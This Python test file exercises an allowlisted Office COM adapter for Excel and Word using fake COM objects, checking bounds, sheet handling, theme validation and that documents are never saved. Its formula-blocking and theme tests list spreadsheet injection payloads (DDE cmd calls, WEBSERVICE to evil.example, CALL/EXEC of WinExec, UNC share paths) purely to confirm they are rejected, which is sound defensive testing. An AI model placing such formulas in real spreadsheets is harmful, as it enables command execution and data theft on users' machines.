"""Headless tests for the extended allowlisted WinCOM Office operations."""

from __future__ import annotations

from pathlib import Path
from types import SimpleNamespace

import pytest

from freefall.server.office_com import (
    ALLOWLIST_OPS,
    MAX_CELLS,
    MAX_FORMULA_CELLS,
    MAX_WORD_INSERT_CHARS,
    MAX_WORD_PARAGRAPH_CHARS,
    MAX_WORD_PARAGRAPHS,
    MUTATING_OFFICE_OPS,
    DANGEROUS_FORMULA_RE,
    OfficeComAdapter,
)


# ---------------------------------------------------------------------------
# Injectable COM doubles (no Microsoft Office required)
# ---------------------------------------------------------------------------


class _FakeColumns:
    def __init__(self, rng: _FakeRange) -> None:
        self._rng = rng

    def AutoFit(self) -> None:
        self._rng.sheet.autofit_calls.append(self._rng.Address)


class _FakeRange:
    def __init__(self, address: str, sheet: _FakeWorksheet) -> None:
        self.Address = address
        self.sheet = sheet
        self.Columns = _FakeColumns(self)
        self._formula = ""

    @property
    def Value(self):
        return self.sheet.values.get(self.Address)

    @Value.setter
    def Value(self, data) -> None:
        self.sheet.write_calls.append((self.Address, data))
        self.sheet.values[self.Address] = data

    @property
    def Formula(self) -> str:
        return self.sheet.formulas.get(self.Address, "")

    @Formula.setter
    def Formula(self, value: str) -> None:
        self.sheet.formula_write_calls.append((self.Address, value))
        self.sheet.formulas[self.Address] = value


class _FakeWorksheet:
    def __init__(
        self,
        name: str,
        index: int,
        used_address: str = "$A$1:$C$3",
    ) -> None:
        self.Name = name
        self.Index = index
        self.UsedRange = SimpleNamespace(Address=used_address)
        self.formulas: dict[str, str] = {}
        self.formula_write_calls: list[tuple[str, str]] = []
        self.autofit_calls: list[str] = []
        self.values: dict[str, object] = {}
        self.write_calls: list[tuple[str, object]] = []
        self.ListObjects = SimpleNamespace(
            Add=lambda _src, rng, _link, _hdr: SimpleNamespace(
                Name="Tabelle1",
                Range=rng,
                TableStyle="",
                ShowAutoFilter=True,
                ShowHeaders=True,
            )
        )

    def Range(self, address: str) -> _FakeRange:
        return _FakeRange(address, self)


class _FakeWorksheets(list):
    def __call__(self, name: str):
        for ws in self:
            if ws.Name == name:
                return ws
        raise KeyError(f"worksheet {name!r} not found")


class _FakeWorkbook:
    def __init__(self, sheets: list[_FakeWorksheet], active: _FakeWorksheet) -> None:
        self.Name = "Extended.xlsx"
        self.Worksheets = _FakeWorksheets(sheets)
        self.Sheets = self.Worksheets
        self.ActiveSheet = active
        self.theme_calls: list[str] = []
        self.save_calls: list[str] = []

    def ApplyTheme(self, theme_path: str) -> None:
        self.theme_calls.append(theme_path)

    def Save(self) -> None:
        self.save_calls.append("Save")
        raise AssertionError("Save must never be called")


class _FakeExcelApp:
    def __init__(self) -> None:
        self.sales = _FakeWorksheet("Sales", 1, "$A$1:$C$3")
        self.summary = _FakeWorksheet("Summary", 2, "$A$1:$B$5")
        self.ActiveWorkbook = _FakeWorkbook([self.sales, self.summary], self.sales)
        self.ActiveSheet = self.sales


class _FakeWordParagraphs:
    def __init__(self, texts: list[str]) -> None:
        self._paragraphs = [
            SimpleNamespace(Range=SimpleNamespace(Text=text)) for text in texts
        ]

    @property
    def Count(self) -> int:
        return len(self._paragraphs)

    def __iter__(self):
        return iter(self._paragraphs)


class _FakeWordContent:
    def __init__(self) -> None:
        self.Text = ""
        self.insert_after_calls: list[str] = []

    def InsertAfter(self, text: str) -> None:
        self.insert_after_calls.append(text)
        self.Text += text


class _FakeWordDocument:
    def __init__(self, texts: list[str] | None = None) -> None:
        self.Name = "Extended.docx"
        self.Paragraphs = _FakeWordParagraphs(texts or [])
        self.Content = _FakeWordContent()
        self.save_calls: list[str] = []

    def Save(self) -> None:
        self.save_calls.append("Save")
        raise AssertionError("Save must never be called")


class _FakeSelection:
    def __init__(self) -> None:
        self.type_text_calls: list[str] = []

    def TypeText(self, text: str) -> None:
        self.type_text_calls.append(text)


class _FakeWordApp:
    def __init__(self, paragraphs: list[str] | None = None) -> None:
        self.ActiveDocument = _FakeWordDocument(paragraphs)
        self.Selection = _FakeSelection()


# ---------------------------------------------------------------------------
# Allowlist and mutation classification
# ---------------------------------------------------------------------------


def test_extended_allowlist_and_mutating_ops_exports():
    assert {
        "excel_list_sheets",
        "excel_auto_fit",
        "excel_add_formula",
        "excel_apply_theme",
        "word_read_paragraphs",
        "word_insert_text",
    } <= ALLOWLIST_OPS
    assert MUTATING_OFFICE_OPS <= ALLOWLIST_OPS
    assert {
        "excel_auto_fit",
        "excel_add_formula",
        "excel_apply_theme",
        "word_insert_text",
    } <= MUTATING_OFFICE_OPS
    assert "excel_list_sheets" not in MUTATING_OFFICE_OPS
    assert "word_read_paragraphs" not in MUTATING_OFFICE_OPS
    for forbidden in ("excel_save_as", "run_vba", "execute_macro", "word_save"):
        assert forbidden not in ALLOWLIST_OPS


# ---------------------------------------------------------------------------
# Excel operations
# ---------------------------------------------------------------------------


def test_excel_list_sheets_reports_used_range_and_active_flag():
    excel = _FakeExcelApp()
    adapter = OfficeComAdapter(com_factory=lambda _prog_id: excel)

    res = adapter.execute("excel_list_sheets")

    assert res["ok"] is True
    assert res["workbook"] == "Extended.xlsx"
    assert res["sheet_count"] == 2
    assert res["sheets"] == [
        {
            "name": "Sales",
            "index": 1,
            "used_rows": 3,
            "used_cols": 3,
            "active": True,
        },
        {
            "name": "Summary",
            "index": 2,
            "used_rows": 5,
            "used_cols": 2,
            "active": False,
        },
    ]


def test_excel_write_range_blocks_formula_injection_but_keeps_normal_values():
    excel = _FakeExcelApp()
    adapter = OfficeComAdapter(com_factory=lambda _prog_id: excel)

    dangerous_values = [
        '=WEBSERVICE("http://evil.example/x")',
        "=cmd|'/C calc'!A0",
        '=HYPERLINK("http://evil.example","click")',
        " =CALL(\"kernel32\",\"WinExec\",\"JJJ\",\"calc\",0)",
        "+cmd|'/C calc'!A0",
        "-WEBSERVICE(\"http://evil.example/x\")",
        "@SUM|'/C calc'!A0",
    ]
    for payload in dangerous_values:
        res = adapter.execute("excel_write_range", start_cell="A1", rows=[[payload]])
        assert res["ok"] is False, payload
        assert res["code"] == "formula_blocked", payload
    assert excel.sales.write_calls == []

    safe_rows = [
        ["Label", -42.5, "+49 123"],
        ["@user", "=SUM(A1:A5)", "  =1+2"],
    ]
    allowed = adapter.execute("excel_write_range", start_cell="A1", rows=safe_rows)
    assert allowed["ok"] is True
    assert len(excel.sales.write_calls) == 1
    written = excel.sales.values["A1:C2"]
    assert written[0] == ("Label", -42.5, "+49 123")
    assert written[1] == ("@user", "=SUM(A1:A5)", "  =1+2")


def test_excel_auto_fit_bounded_and_never_saves():
    excel = _FakeExcelApp()
    adapter = OfficeComAdapter(com_factory=lambda _prog_id: excel)

    res = adapter.execute("excel_auto_fit", cell_range="A1:C3", sheet="Summary")

    assert res["ok"] is True
    assert res["sheet"] == "Summary"
    assert res["cells"] == 9
    assert res["saved"] is False
    assert excel.summary.autofit_calls == ["A1:C3"]
    assert excel.sales.autofit_calls == []
    assert excel.ActiveWorkbook.save_calls == []

    over = adapter.execute("excel_auto_fit", cell_range="A1:Z300")
    assert over["ok"] is False
    assert over["code"] == "range_too_large"
    assert excel.summary.autofit_calls == ["A1:C3"]
    assert excel.ActiveWorkbook.save_calls == []

    missing_sheet = adapter.execute("excel_auto_fit", cell_range="A1:B2", sheet="Nope")
    assert missing_sheet["ok"] is False
    assert missing_sheet["code"] == "sheet_not_found"
    assert excel.summary.autofit_calls == ["A1:C3"]


def test_excel_auto_fit_and_add_formula_respect_sheet_prefix():
    excel = _FakeExcelApp()
    adapter = OfficeComAdapter(com_factory=lambda _prog_id: excel)

    prefixed = adapter.execute("excel_auto_fit", cell_range="Summary!A1:B2")
    assert prefixed["ok"] is True
    assert prefixed["sheet"] == "Summary"
    assert excel.summary.autofit_calls == ["A1:B2"]
    assert excel.sales.autofit_calls == []

    quoted = adapter.execute("excel_auto_fit", cell_range="'Summary'!B2:C3", sheet="summary")
    assert quoted["ok"] is True
    assert quoted["sheet"] == "Summary"
    assert excel.summary.autofit_calls == ["A1:B2", "B2:C3"]

    with pytest.raises(ValueError, match="conflicting sheet"):
        adapter.excel_auto_fit("Summary!A1:B2", sheet="Sales")
    assert adapter.execute(
        "excel_auto_fit", cell_range="Summary!A1:B2", sheet="Sales"
    )["ok"] is False

    formula = adapter.execute(
        "excel_add_formula", cell_ref="Summary!B2", formula="=A1+1"
    )
    assert formula["ok"] is True
    assert formula["sheet"] == "Summary"
    assert formula["cell"] == "B2"
    assert excel.summary.formulas["B2"] == "=A1+1"
    assert excel.sales.formulas == {}

    column = adapter.execute(
        "excel_add_formula", cell_ref="'Summary'!C2:C4", formula="=B2*2"
    )
    assert column["ok"] is True
    assert column["sheet"] == "Summary"
    assert column["cell"] == "C2:C4"
    assert excel.summary.formulas["C2:C4"] == "=B2*2"

    with pytest.raises(ValueError, match="conflicting sheet"):
        adapter.excel_add_formula("Summary!B2", "=A1+1", sheet="Sales")
    assert excel.sales.formulas == {}


def test_excel_add_formula_writes_safe_formulas_and_blocks_injection():
    excel = _FakeExcelApp()
    adapter = OfficeComAdapter(com_factory=lambda _prog_id: excel)

    single = adapter.execute("excel_add_formula", cell_ref="C2", formula="=SUM(A2:A11)")
    assert single["ok"] is True
    assert single["cell"] == "C2"
    assert single["cells_written"] == 1
    assert single["saved"] is False
    assert excel.sales.formulas["C2"] == "=SUM(A2:A11)"

    column = adapter.execute("excel_add_formula", cell_ref="C2:C11", formula="=A2*2")
    assert column["ok"] is True
    assert column["cell"] == "C2:C11"
    assert column["cells_written"] == 10
    assert excel.sales.formulas["C2:C11"] == "=A2*2"

    dangerous_formulas = [
        '=WEBSERVICE("http://evil.example/x")',
        '=FILTERXML("<x/>","//a")',
        '=HYPERLINK("http://evil.example","click")',
        '=CALL("kernel32","WinExec","JJJ","calc",0)',
        '=REGISTER.ID("kernel32","WinExec","JJJ")',
        '=EXEC("cmd")',
        '=RTD("a","b","c")',
        '=SQL.REQUEST("DSN=evil")',
        "=cmd|'/C calc'!A0",
        r"='\\evil\share\[x.xlsx]S1'!A1",
        "=[Book.xlsx]Sheet1!A1",
    ]
    before = dict(excel.sales.formulas)
    for formula in dangerous_formulas:
        assert DANGEROUS_FORMULA_RE.search(formula) is not None
        denied = adapter.execute("excel_add_formula", cell_ref="C2", formula=formula)
        assert denied["ok"] is False, formula
        assert denied["code"] == "formula_blocked", formula
        assert denied["op"] == "excel_add_formula"
    assert excel.sales.formulas == before

    invalid_prefix = adapter.execute("excel_add_formula", cell_ref="C2", formula="SUM(A1:A2)")
    assert invalid_prefix["ok"] is False
    assert invalid_prefix["code"] == "invalid_formula"

    multi_col = adapter.execute("excel_add_formula", cell_ref="A1:B2", formula="=1+2")
    assert multi_col["ok"] is False
    assert multi_col["code"] == "invalid_range"

    max_allowed = adapter.execute(
        "excel_add_formula",
        cell_ref=f"C2:C{MAX_FORMULA_CELLS + 1}",
        formula="=1+1",
    )
    assert max_allowed["ok"] is True
    assert max_allowed["cells_written"] == MAX_FORMULA_CELLS

    too_many = adapter.execute(
        "excel_add_formula",
        cell_ref=f"C2:C{MAX_FORMULA_CELLS + 3}",
        formula="=1+1",
    )
    assert too_many["ok"] is False
    assert too_many["code"] == "range_too_large"
    assert excel.ActiveWorkbook.save_calls == []


def test_excel_apply_theme_rejects_unsafe_and_accepts_local_thmx(tmp_path: Path, monkeypatch):
    excel = _FakeExcelApp()
    adapter = OfficeComAdapter(com_factory=lambda _prog_id: excel)

    unsafe = [
        r"\\evil\share\theme.thmx",
        "//evil/share/theme.thmx",
        "/\\evil\\share\\theme.thmx",
        "\\/evil\\share\\theme.thmx",
        "https://evil.example/theme.thmx",
        "http://evil.example/theme.thmx",
        str(tmp_path / "theme.txt"),
        str(tmp_path / "dir" / ".." / "theme.thmx"),
    ]
    for candidate in unsafe:
        res = adapter.execute("excel_apply_theme", theme_path_or_name=candidate)
        assert res["ok"] is False, candidate
        assert res["code"] == "invalid_theme", candidate
    assert excel.ActiveWorkbook.theme_calls == []

    missing = adapter.execute(
        "excel_apply_theme",
        theme_path_or_name=str(tmp_path / "missing.thmx"),
    )
    assert missing["ok"] is False
    assert missing["code"] == "theme_not_found"

    monkeypatch.setenv("APPDATA", str(tmp_path / "empty_appdata"))
    monkeypatch.setenv("PROGRAMFILES", str(tmp_path / "empty_pf"))
    monkeypatch.setenv("PROGRAMFILES(X86)", str(tmp_path / "empty_pf86"))
    builtin = adapter.execute("excel_apply_theme", theme_path_or_name="Office")
    assert builtin["ok"] is False
    assert builtin["code"] == "theme_not_found"

    o365_dir = tmp_path / "pf_o365" / "Microsoft Office" / "root" / "Document Themes 16"
    o365_dir.mkdir(parents=True)
    o365_theme = o365_dir / "Office Theme.thmx"
    o365_theme.write_bytes(b"fake-o365-theme")
    monkeypatch.setenv("PROGRAMFILES", str(tmp_path / "pf_o365"))
    o365_res = adapter.execute("excel_apply_theme", theme="Office")
    assert o365_res["ok"] is True
    assert o365_res["theme"] == str(o365_theme)
    assert o365_res["saved"] is False

    safe_theme = tmp_path / "Custom.thmx"
    safe_theme.write_bytes(b"fake-theme")
    applied = adapter.execute("excel_apply_theme", theme_path_or_name=str(safe_theme))
    assert applied["ok"] is True
    assert applied["theme"] == str(safe_theme)
    assert applied["theme_name"] == "Custom.thmx"
    assert applied["saved"] is False
    assert excel.ActiveWorkbook.theme_calls == [str(o365_theme), str(safe_theme)]
    assert excel.ActiveWorkbook.save_calls == []


# ---------------------------------------------------------------------------
# Word operations
# ---------------------------------------------------------------------------


def test_word_read_paragraphs_bounds_and_skips_empty():
    word = _FakeWordApp(["", "Title", "   \r", "Body one", "Body two"])
    adapter = OfficeComAdapter(com_factory=lambda _prog_id: word)

    res = adapter.execute("word_read_paragraphs", max_paragraphs=2)
    assert res["ok"] is True
    assert res["paragraph_count"] == 5
    assert res["returned_count"] == 2
    assert res["paragraphs"] == ["Title", "Body one"]
    assert res["char_count"] == len("Title\nBody one")
    assert res["truncated"] is False

    many_word = _FakeWordApp([f"P{i}" for i in range(MAX_WORD_PARAGRAPHS + 50)])
    many_adapter = OfficeComAdapter(com_factory=lambda _prog_id: many_word)
    clamped = many_adapter.execute("word_read_paragraphs", max_paragraphs=999)
    assert clamped["ok"] is True
    assert clamped["returned_count"] == MAX_WORD_PARAGRAPHS
    assert len(clamped["paragraphs"]) == MAX_WORD_PARAGRAPHS

    long_word = _FakeWordApp(["A" * 20000, "B" * 20000])
    long_adapter = OfficeComAdapter(com_factory=lambda _prog_id: long_word)
    bounded_chars = long_adapter.execute("word_read_paragraphs")
    assert bounded_chars["ok"] is True
    assert bounded_chars["truncated"] is True
    assert bounded_chars["char_count"] == MAX_WORD_PARAGRAPH_CHARS
    assert sum(len(p) for p in bounded_chars["paragraphs"]) <= MAX_WORD_PARAGRAPH_CHARS

    negative = many_adapter.execute("word_read_paragraphs", max_paragraphs=-1)
    assert negative["ok"] is False
    assert negative["code"] == "invalid_args"

    zero = many_adapter.execute("word_read_paragraphs", max_paragraphs=0)
    assert zero["ok"] is True
    assert zero["paragraphs"] == []


def test_word_insert_text_bounds_positions_and_never_saves():
    word = _FakeWordApp(["Hello"])
    adapter = OfficeComAdapter(com_factory=lambda _prog_id: word)
    doc = word.ActiveDocument

    end_res = adapter.execute("word_insert_text", text=" world", at="end")
    assert end_res["ok"] is True
    assert end_res["at"] == "end"
    assert end_res["chars_inserted"] == 6
    assert end_res["saved"] is False
    assert doc.Content.insert_after_calls == [" world"]

    sel_res = adapter.execute("word_insert_text", text="selected", at="selection")
    assert sel_res["ok"] is True
    assert sel_res["at"] == "selection"
    assert word.Selection.type_text_calls == ["selected"]

    too_long = adapter.execute(
        "word_insert_text",
        text="x" * (MAX_WORD_INSERT_CHARS + 1),
        at="end",
    )
    assert too_long["ok"] is False
    assert too_long["code"] == "text_too_long"
    assert doc.Content.insert_after_calls == [" world"]

    bad_position = adapter.execute("word_insert_text", text="x", at="middle")
    assert bad_position["ok"] is False
    assert bad_position["code"] == "invalid_args"

    max_allowed = adapter.execute(
        "word_insert_text",
        text="y" * MAX_WORD_INSERT_CHARS,
        at="end",
    )
    assert max_allowed["ok"] is True
    assert max_allowed["chars_inserted"] == MAX_WORD_INSERT_CHARS
    assert doc.save_calls == []


def test_default_com_factory_fails_closed_without_spawning_dispatch(monkeypatch):
    import sys
    import types

    import freefall.server.office_com as office_com

    dispatch_calls: list[str] = []

    fake_win32_client = types.SimpleNamespace(
        GetActiveObject=lambda prog_id: (_ for _ in ()).throw(RuntimeError("MK_E_UNAVAILABLE")),
        Dispatch=lambda prog_id: dispatch_calls.append(prog_id),
    )
    fake_win32 = types.SimpleNamespace(client=fake_win32_client)
    monkeypatch.setitem(sys.modules, "win32com", fake_win32)
    monkeypatch.setitem(sys.modules, "win32com.client", fake_win32_client)
    monkeypatch.setattr(office_com, "_excel_app_from_window", lambda: None)

    adapter = OfficeComAdapter()
    res = adapter.execute("excel_inspect")

    assert res["ok"] is False
    assert res["code"] == "office_not_running"
    assert dispatch_calls == []


def test_excel_execute_accepts_range_alias_for_all_range_ops():
    excel = _FakeExcelApp()
    adapter = OfficeComAdapter(com_factory=lambda _prog_id: excel)

    read_res = adapter.execute("excel_read_range", range="A1:B2")
    assert read_res["ok"] is True
    assert read_res["range"] == "A1:B2"

    write_res = adapter.execute("excel_write_range", range="E1:E1", rows=[["Summe"]])
    assert write_res["ok"] is True
    assert write_res["range"] == "E1:E1"

    formula_res = adapter.execute("excel_add_formula", range="E2:E3", formula="=SUM(A2:D2)")
    assert formula_res["ok"] is True
    assert formula_res["cell"] == "E2:E3"

    fit_res = adapter.execute("excel_auto_fit", range="A1:E3")
    assert fit_res["ok"] is True
    assert excel.sales.autofit_calls == ["A1:E3"]

    fmt_res = adapter.execute("excel_format_table", range="A1:B2", style="TableStyleLight10")
    assert fmt_res["ok"] is True
    assert fmt_res["style"] == "TableStyleLight10"
